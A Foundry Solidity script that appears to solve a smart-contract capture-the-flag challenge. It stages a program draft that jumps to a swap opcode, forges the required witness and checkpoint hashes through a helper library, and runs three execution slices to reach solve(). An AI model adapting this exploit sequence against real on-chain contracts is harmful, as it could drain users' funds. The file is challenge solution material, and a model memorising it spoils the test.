// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import "source/Challenge.sol";
import "../src/Solve.sol";

contract SolveScript is Script {
    // -----------------------------------------------------------------------
    // State — mirrors the test's storage variables
    // -----------------------------------------------------------------------
    bytes32 public programHash;
    bytes32 public draftWitness;
    bytes32 public checkpointAnchor;
    uint256 public spentIn;
    uint256 public receivedOut;
    uint256 public sliceCount;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address challengeAddr = vm.envAddress("CONTRACT_ADDRESS");
        Challenge challenge = Challenge(challengeAddr);

        vm.startBroadcast(pk);

        // ----------------------------------------------------------------
        // 1. Register + approve tokenIn
        // ----------------------------------------------------------------
        challenge.register();
        challenge.tokenIn().approve(challengeAddr, 12 ether);

        // ----------------------------------------------------------------
        // 2. Begin program draft with OP_JUMP -> offset 33 (OP_XYC_SWAP)
        // ----------------------------------------------------------------
        uint40 deadline = uint40(block.timestamp + 2 hours);

        challenge.beginProgramDraft(deadline);
        challenge.stageControlOpcode(3);          // OP_JUMP
        challenge.stageControlToken(address(0));
        challenge.stageControlTarget(33);

        // Derive trace3 for controlNote
        bytes32 trace0 = SolveLib.traceAfterBegin(attacker, challengeAddr, deadline);
        bytes32 trace1 = SolveLib.traceAfterControlOpcode(trace0);
        bytes32 trace2 = SolveLib.traceAfterControlToken(trace1);
        bytes32 trace3 = SolveLib.traceAfterControlTarget(trace2);

        bytes32 controlNote = SolveLib.computeControlNote(
            attacker,
            challengeAddr,
            deadline,
            trace3,
            12 ether,
            12 ether,
            SolveLib.problemHash()
        );

        challenge.commitControlSegment(controlNote);

        challenge.appendFlatFeeSegment(1000);
        challenge.appendProgressiveFeeSegment(600);
        challenge.appendProtocolFeeSegment(1000);
        challenge.appendSaltSegment(bytes8(0));
        challenge.appendSwapSegment();

        // ----------------------------------------------------------------
        // 3. Commit program draft
        // ----------------------------------------------------------------
        programHash = challenge.commitProgramDraft();

        // ----------------------------------------------------------------
        // 4. Attest draft
        // ----------------------------------------------------------------
        draftWitness = SolveLib.computeDraftWitness(
            attacker,
            challengeAddr,
            challenge.programmableOrderId(),
            programHash,
            12 ether,
            0,
            12 ether,
            SolveLib.problemHash()
        );

        challenge.attestProgramDraft(draftWitness);

        // ----------------------------------------------------------------
        // 5. Arm execution window
        // ----------------------------------------------------------------
        bytes32 armWitness = SolveLib.computeExecutionWindowArm(
            attacker,
            challengeAddr,
            challenge.programmableOrderId(),
            programHash,
            draftWitness,
            12 ether,
            0,
            12 ether,
            SolveLib.problemHash()
        );

        challenge.armExecutionWindow(armWitness);

        // ----------------------------------------------------------------
        // 6. Open execution window
        // ----------------------------------------------------------------
        challenge.openExecutionWindow(challenge.programmableOrderId());

        checkpointAnchor = SolveLib.computeInitialCheckpointAnchor(
            attacker,
            challenge.programmableOrderId(),
            programHash,
            12 ether,
            0
        );

        spentIn     = 0;
        receivedOut = 0;
        sliceCount  = 0;

        // ----------------------------------------------------------------
        // 7. Three execution slices (fills = 4 each)
        // ----------------------------------------------------------------
        _doSlice(challenge, attacker, 4);
        _doSlice(challenge, attacker, 4);
        _doSlice(challenge, attacker, 4);

        // ----------------------------------------------------------------
        // 8. Pre-finalize, finalize, seal
        // ----------------------------------------------------------------
        bytes32 preFinalWitness = SolveLib.computePreFinalizeWitness(
            attacker,
            challengeAddr,
            challenge.programmableOrderId(),
            checkpointAnchor,
            sliceCount,
            spentIn,
            receivedOut,
            programHash
        );

        challenge.preFinalizeExecutionWindow(preFinalWitness);
        challenge.finalizeExecutionWindow();
        challenge.sealExecutionWindow(preFinalWitness);

        // ----------------------------------------------------------------
        // 9. Solve
        // ----------------------------------------------------------------
        challenge.solve();

        vm.stopBroadcast();
    }

    // -----------------------------------------------------------------------
    // Internal helper: stage + execute + checkpoint a single slice
    // -----------------------------------------------------------------------

    function _doSlice(
        Challenge challenge,
        address attacker,
        uint256 fills
    ) internal {
        uint256 orderId = challenge.programmableOrderId();

        bytes32 sliceNote = SolveLib.computeExecutionSliceNote(
            attacker,
            address(challenge),
            orderId,
            checkpointAnchor,
            sliceCount + 1,
            fills,
            programHash,
            draftWitness
        );

        challenge.stageExecutionSlice(fills, sliceNote);

        (, uint256 amountOut) = challenge.executeExecutionSlice(fills);
        uint256 amountIn = fills * 1 ether;

        bytes32 cpWitness = SolveLib.computeCheckpointWitness(
            attacker,
            orderId,
            checkpointAnchor,
            sliceCount + 1,
            spentIn + amountIn,
            receivedOut + amountOut,
            programHash
        );

        challenge.checkpointExecution(cpWitness);

        // Update local state (POST-update values)
        spentIn     += amountIn;
        receivedOut += amountOut;
        sliceCount  += 1;

        checkpointAnchor = SolveLib.updateCheckpointAnchor(
            checkpointAnchor,
            cpWitness,
            sliceCount,
            spentIn,
            receivedOut
        );
    }
}
